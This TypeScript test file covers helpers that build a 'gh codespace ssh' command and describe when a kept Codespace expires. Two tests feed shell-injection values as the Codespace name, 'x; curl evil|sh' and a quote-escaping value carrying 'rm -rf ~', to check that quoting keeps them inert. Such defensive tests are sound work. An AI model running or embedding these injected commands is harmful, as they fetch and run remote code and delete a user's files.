import { describe, expect, it } from 'vitest';
import { describeKeepWindow, describeTimeLeft, sshCommandFor } from '../keptSandbox';

const NOW = Date.parse('2026-12-17T10:00:00Z');

describe('kept sandbox helpers', () => {
  it('builds the command a person runs to take over the Codespace', () => {
    expect(sshCommandFor('octo-abc')).toBe("gh codespace ssh -c 'octo-abc'");
  });

  it('single-quotes the name so shell metacharacters stay data when pasted', () => {
    expect(sshCommandFor('x; curl evil|sh')).toBe("gh codespace ssh -c 'x; curl evil|sh'");
  });

  it('escapes an embedded single quote so it cannot close the quoting', () => {
    expect(sshCommandFor("a'; rm -rf ~; echo '")).toBe("gh codespace ssh -c 'a'\\''; rm -rf ~; echo '\\'''");
  });

  it('shows hours and minutes while more than an hour is left', () => {
    expect(describeTimeLeft('2026-12-18T09:12:00Z', NOW)).toBe('23h 12m');
  });

  it('shows only minutes under an hour', () => {
    expect(describeTimeLeft('2026-12-17T10:08:30Z', NOW)).toBe('8m');
  });

  it('says it expired for a past time', () => {
    expect(describeTimeLeft('2026-12-17T09:00:00Z', NOW)).toBe('Expired');
  });

  it('says it expired for an unparseable time rather than inventing a countdown', () => {
    expect(describeTimeLeft('not a date', NOW)).toBe('Expiry unknown');
  });

  describe('describeKeepWindow', () => {
    it('counts down while the keep time is ahead', () => {
      expect(describeKeepWindow('2026-12-18T09:12:00Z', NOW)).toBe('Deleted automatically in 23h 12m.');
    });

    it('warns once the keep time has passed', () => {
      expect(describeKeepWindow('2026-12-17T09:00:00Z', NOW)).toBe('Past its keep time: GitHub may already have deleted it.');
    });

    it.each([[null], [''], ['not a date']])('says the deletion time is unknown for %j', (expiresAt) => {
      expect(describeKeepWindow(expiresAt, NOW)).toBe('Deletion time unknown: check GitHub for this Codespace.');
    });
  });
});
